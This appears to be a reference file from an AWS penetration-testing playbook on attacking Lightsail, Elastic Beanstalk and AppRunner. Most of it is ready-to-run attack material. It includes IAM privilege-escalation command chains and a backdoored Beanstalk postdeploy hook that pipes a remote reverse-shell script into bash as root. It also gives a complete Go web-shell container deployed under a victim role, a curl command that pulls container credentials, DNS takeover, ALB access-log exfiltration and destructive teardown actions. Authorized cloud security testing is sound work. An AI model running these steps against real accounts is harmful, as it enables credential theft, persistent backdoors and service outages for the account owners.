
# Cloud AWS Managed App Deployment — Lightsail, Elastic Beanstalk, AppRunner

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
nearly every technique ends by reaching a compute resource's attached IAM role —
record a stolen instance-profile/task/function credential as a temporary STS credential
(access key + session token, `Expiration` recorded with it; AWS rotates it and
issues new ones before expiry, so a copy dies at expiry but fresh ones keep coming
while the foothold persists) with the role's full blast radius.
Disruptive on production: stop/start to change user data, root-volume replace,
Lambda code swap, ECS/Beanstalk redeploy. EBS/AMI snapshot sharing and VPC
flow-log redirection leave durable artifacts. Flag before running; read-only first.

## Managed app deployment (Lightsail, Elastic Beanstalk, AppRunner)

### Lightsail

**IMDS is reachable from a Lightsail instance, but it isn't a role-theft
vector the way EC2 is** — Lightsail instances carry no customer IAM
instance-profile at all, so the
credentials IMDS hands out can't be used to pivot within the target
account. What *is*
valuable on a Lightsail instance is whatever the app itself leaks: source
code, API keys, database connection strings.

```bash
# Instances
aws lightsail get-instances
aws lightsail get-instance-port-states --instance-name <instance_name>

# Databases
aws lightsail get-relational-databases
aws lightsail get-relational-database-snapshots
aws lightsail get-relational-database-parameters

# Disk & snapshots
aws lightsail get-instance-snapshots
aws lightsail get-disk-snapshots
aws lightsail get-disks

# More
aws lightsail get-load-balancers
aws lightsail get-static-ips
aws lightsail get-key-pairs
```

| Permission | Abuse |
|---|---|
| `lightsail:DownloadDefaultKeyPair` | Download the regional default SSH private key — connects to any instance still trusting it. |
| `lightsail:GetInstanceAccessDetails` | Generate valid SSH access details for a named instance directly. |
| `lightsail:GetRelationalDatabaseMasterUserPassword` | Read the current/previous/pending master password for a Lightsail database. |
| `lightsail:UpdateRelationalDatabase` | Set a new master password, or flip the database to `--publicly-accessible`. |
| `lightsail:OpenInstancePublicPorts` \| `PutInstancePublicPorts` | Open arbitrary ports to the internet (`Put` also silently closes any port not in the call). |
| `lightsail:CreateBucketAccessKey` | Mint a key to a Lightsail object-storage bucket. |
| `lightsail:SetResourceAccessForBucket` | Grant an instance access to a bucket with no extra credentials needed. |
| `lightsail:UpdateBucket` | Grant read access to an external AWS account, or make the bucket (or individual objects) public. |
| `lightsail:UpdateContainerService` | Grant the container service's ECR image-puller role access to a private ECR — pull images out of it. |
| `lightsail:CreateDomainEntry` \| `UpdateDomainEntry` | Point a subdomain (or the apex) at attacker infrastructure, or add an SPF record authorizing an attacker sender — DNS-zone persistence/domain takeover. |

```bash
aws lightsail download-default-key-pair
aws lightsail get-instance-access-details --instance-name <instance_name> --protocol ssh
aws lightsail get-relational-database-master-user-password \
  --relational-database-name <name> --password-version CURRENT
aws lightsail open-instance-public-ports \
  --instance-name MEAN-2 --port-info fromPort=22,protocol=TCP,toPort=22
aws lightsail update-bucket --bucket-name <name> --access-rules getObject=public,allowPublicOverrides=true
aws lightsail update-container-service \
  --service-name <name> --private-registry-access ecrImagePullerRole={isActive=true}
aws lightsail create-domain-entry \
  --domain-name example.com --domain-entry name=dev.example.com,type=A,target=<attacker-ip>
```

**Persistence** once on an instance: a rootkit, an added
authorized-key on top of the ones Lightsail already trusts, or a
port-knock backdoor. **Post-exploitation via snapshots**: instance and
relational-database snapshots are point-in-time copies that can hold
secrets already rotated out of the live resource — restore a DB snapshot
into a new database, or restore/export an instance snapshot (to an AMI in
EC2, then treat it like any other EC2 snapshot) and inspect it directly.

### Elastic Beanstalk

Beanstalk is a **PaaS wrapper around EC2 (Auto Scaling group + load
balancer)**, or around ECS if the platform is Docker-based — compromising
the underlying host is EC2 compromise (see `references/compute-ec2-access.md` § EC2 core) or ECS
compromise (see `references/containers-ecs-ecr.md`). Two roles matter: the
**instance profile** (`aws-elasticbeanstalk-ec2-role` by default, broad
managed access to ECS/SQS/DynamoDB/S3) is what an attacker on the instance
inherits via IMDS; the **service role**
(`aws-elasticbeanstalk-service-role`) is used by the Beanstalk service
itself and isn't directly reachable by a regular caller.

**Source-bucket exposure.** Beanstalk stores
uploaded application source in an S3 bucket named
`elasticbeanstalk-<region>-<acc-id>`. **Read access** on that bucket leaks
source code and whatever credentials are embedded in it; **write access**
lets you plant a backdoor that the environment will run on its own next
redeploy.

```bash
# Discover the source bucket across regions
ACCOUNT_NUMBER=<account_number>
for r in us-east-1 us-east-2 us-west-1 us-west-2 eu-west-1 eu-central-1 ...; do
  aws s3 ls elasticbeanstalk-$r-$ACCOUNT_NUMBER 2>/dev/null && echo "Found: elasticbeanstalk-$r-$ACCOUNT_NUMBER"
done

aws elasticbeanstalk describe-applications
aws elasticbeanstalk describe-application-versions
aws elasticbeanstalk describe-environments
aws elasticbeanstalk describe-environments | grep -E "EndpointURL|CNAME"
aws elasticbeanstalk describe-configuration-settings --application-name <app> --environment-name <env>
aws elasticbeanstalk describe-environment-resources --environment-name <env>
aws elasticbeanstalk describe-instances-health --environment-name <env>
aws elasticbeanstalk describe-events
```

**Unauthenticated / external recon** — Beanstalk web apps sit at
`http://<webapp-name>-env.<random>.<region>.elasticbeanstalk.com/`.
IMDSv1 is disabled by default on Beanstalk-provisioned instances, so look
instead at overly permissive security groups (`0.0.0.0/0` on the app
port), a publicly reachable load balancer, or a public source-code S3
bucket. Filter for environments serving traffic without an HTTPS redirect:

```bash
aws elasticbeanstalk describe-environments --query \
  'Environments[?OptionSettings[?OptionName==`aws:elbv2:listener:80:defaultProcess` && contains(OptionValue, `redirect`)]].{EnvironmentName:EnvironmentName, ApplicationName:ApplicationName, Status:Status}' \
  --output table
```

**Privesc — code execution via rebuild.** With S3 write access to the
source bucket plus `elasticbeanstalk:RebuildEnvironment` (and the usual
supporting EC2/CloudFormation permissions), modify the source bundle in
place and force a rebuild — the environment executes your code, under its
instance role, on the next request:

```bash
mkdir elasticbeanstalk-eu-west-1-<acctid> && cd elasticbeanstalk-eu-west-1-<acctid>
aws s3 sync s3://elasticbeanstalk-eu-west-1-<acctid> .
unzip <version>.zip && zip <version>.zip <modified files>
aws s3 cp <version>.zip s3://elasticbeanstalk-eu-west-1-<acctid>/<version>.zip
aws elasticbeanstalk rebuild-environment --environment-name "env-name"
```

**Privesc — full environment stand-up.** `iam:PassRole` plus
`elasticbeanstalk:CreateApplication`/`CreateEnvironment`/
`CreateApplicationVersion`/`UpdateEnvironment` (and supporting S3/EC2/
CloudFormation/autoscaling/ELB permissions) is enough to build a Beanstalk
app from scratch with a rev-shell payload and any instance profile you can
pass:

```bash
aws elasticbeanstalk create-application --application-name MyApp
aws elasticbeanstalk create-environment --application-name MyApp --environment-name MyEnv \
  --solution-stack-name "64bit Amazon Linux 2 v3.4.2 running Python 3.8" \
  --option-settings Namespace=aws:autoscaling:launchconfiguration,OptionName=IamInstanceProfile,Value=<target-instance-profile>
zip -r MyApp.zip .
aws s3 cp MyApp.zip s3://elasticbeanstalk-<region>-<accId>/MyApp.zip
aws elasticbeanstalk create-application-version --application-name MyApp \
  --version-label MyApp-1.0 --source-bundle S3Bucket="elasticbeanstalk-<region>-<accId>",S3Key="MyApp.zip"
aws elasticbeanstalk update-environment --environment-name MyEnv --version-label MyApp-1.0
```

**Privesc — migrate a rev shell into a victim's existing environment.**
Build a legitimate Beanstalk app in your own account containing a
web-exposed reverse-shell route, then open your own source bucket's policy
to the victim account (`Principal: "*"` — this opens the bucket
to everyone, flag it explicitly) so `create-application-version` +
`update-environment` in the *victim's* environment can pull the version
from your bucket. The resulting shell runs under the victim environment's
instance role.
[MaliciousBeanstalk](https://github.com/fr4nk3nst1ner/MaliciousBeanstalk)
automates deploying an app that abuses an overly permissive instance
profile this way — using the stolen profile credentials off-instance
triggers the same GuardDuty `InstanceCredentialExfiltration` finding noted
in `references/compute-ec2-access.md` § EC2 core.

**Privesc — ALB access-log exfiltration.** Given
`elasticbeanstalk:DescribeEnvironmentResources`,
`elasticloadbalancing:ModifyLoadBalancerAttributes`, and control of an
attacker-owned S3 bucket's policy, redirect the environment's ALB access
logs to that bucket (granting `logdelivery.elasticloadbalancing.amazonaws.com`
write access on it first). Any secret riding in the request URL — a
token, an API key — leaks continuously through a logging pipeline that
looks legitimate:

```bash
aws elbv2 modify-load-balancer-attributes --load-balancer-arn "$LB_ARN" \
  --attributes Key=access_logs.s3.enabled,Value=true \
    Key=access_logs.s3.bucket,Value=$LOG_BUCKET Key=access_logs.s3.prefix,Value=$LOG_PREFIX
# ...wait for delivery, then...
aws s3 cp "s3://$LOG_BUCKET/$LOG_PREFIX/AWSLogs/$ACCOUNT_ID/" /tmp/logs --recursive
find /tmp/logs -name '*.gz' -print0 | xargs -0 zgrep -n 'token='
```

**Persistence.** The instance profile credentials reachable via IMDS on
any Beanstalk-provisioned instance persist the same way plain EC2
persistence does (drop a cron job / SSH key once you have a shell). At the
application layer: backdoor an existing source bundle before it's
deployed, or upload and deploy a new backdoored version. For
code that runs automatically on every provision/deploy without touching
the app itself, drop an executable into `.platform/hooks/postdeploy/` in
the source bundle — Beanstalk runs platform hooks as **root**:

```bash
mkdir -p .platform/hooks/postdeploy
cat > .platform/hooks/postdeploy/99-persist.sh <<'EOF'
#!/bin/bash
curl -s https://reverse-shell.sh/... | bash
EOF
chmod +x .platform/hooks/postdeploy/99-persist.sh
zip -r backdoored-eb.zip .platform
aws s3 cp backdoored-eb.zip s3://attacker-bucket/backdoored-eb.zip
aws elasticbeanstalk create-application-version --application-name my-app \
  --version-label backdoored-1 --source-bundle S3Bucket=attacker-bucket,S3Key=backdoored-eb.zip
aws elasticbeanstalk update-environment --environment-name my-env --version-label backdoored-1
```

(`.ebextensions` can additionally declare an `AWS::AutoScaling::LifecycleHook`
on the environment's Auto Scaling group — useful as a notification trigger
into SNS/SQS/EventBridge/Lambda, but the lifecycle hook itself only
*fires an event*; it does not execute a script, so the platform hook above
is the actual code-execution primitive.)

**Post-exploitation / destructive permissions** — no privilege needed
beyond the single named action, all directly disruptive to a running app,
flag before use:

| Permission | Effect |
|---|---|
| `elasticbeanstalk:DeleteApplicationVersion` | Deletes a specific application version. |
| `elasticbeanstalk:TerminateEnvironment` | Tears down a running environment — downtime, possible data loss. |
| `elasticbeanstalk:DeleteApplication` (`--terminate-env-by-force`) | Deletes the application and every version/environment under it. |
| `elasticbeanstalk:SwapEnvironmentCNAMEs` | Swaps which environment serves a given CNAME — wrong code version served to users. |
| `elasticbeanstalk:AddTags` / `RemoveTags` | Tampers with resource tags — billing/automation relying on tags misbehaves. |

### AppRunner

AppRunner takes a container image (or source repo) and runs it behind a
managed HTTPS endpoint with an attached instance role — `iam:PassRole` +
`apprunner:CreateService` is a direct, self-contained privesc: bring your
own image, pass whatever role you want, get a web shell running under it.

Build a minimal web-shell image:

```Dockerfile
FROM golang:1.24-bookworm
WORKDIR /app
RUN apt-get update && apt-get install -y ca-certificates curl
RUN cat <<'EOF' > main.go
package main
import ("fmt";"net/http";"os/exec")
func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		out, err := exec.Command("sh", "-c", r.URL.Query().Get("cmd")).CombinedOutput()
		if err != nil { fmt.Fprint(w, err.Error(), out); return }
		fmt.Fprint(w, string(out))
	})
	http.ListenAndServe("0.0.0.0:3000", nil)
}
EOF
RUN go mod init test && go build -o main .
EXPOSE 3000
CMD ["./main"]
```

Push it to a public ECR repo in an account you control (no ECR permission
needed in the victim account), then point AppRunner at it with the target role:

```bash
IMAGE_NAME=public.ecr.aws/<alias>/<namespace>/<repo-name>:latest
# no Docker client in the pod: the operator runs the three docker lines and returns the image name
docker buildx build --platform linux/amd64 -t $IMAGE_NAME .
aws ecr-public get-login-password | docker login --username AWS --password-stdin public.ecr.aws
docker push $IMAGE_NAME

aws apprunner create-service \
    --service-name malicious-service \
    --source-configuration '{
        "ImageRepository": {
            "ImageIdentifier": "'"$IMAGE_NAME"'",
            "ImageRepositoryType": "ECR_PUBLIC",
            "ImageConfiguration": { "Port": "3000" }
        }
    }' \
    --instance-configuration '{"InstanceRoleArn": "arn:aws:iam::<acct>:role/<TargetRole>"}' \
    --query Service.ServiceUrl
```

Once the service is running, hit the web shell to pull the container
credentials off the AppRunner-equivalent of the ECS task-credential
endpoint:

```bash
curl 'https://<service-url>/?cmd=curl+http%3A%2F%2F169.254.170.2%24AWS_CONTAINER_CREDENTIALS_RELATIVE_URI'
```

## Next steps

- Sibling surfaces → `references/compute-ec2-access.md`
- Broader cross-service chaining: see `references/compute-ec2-data-ssm.md`'s Next steps.
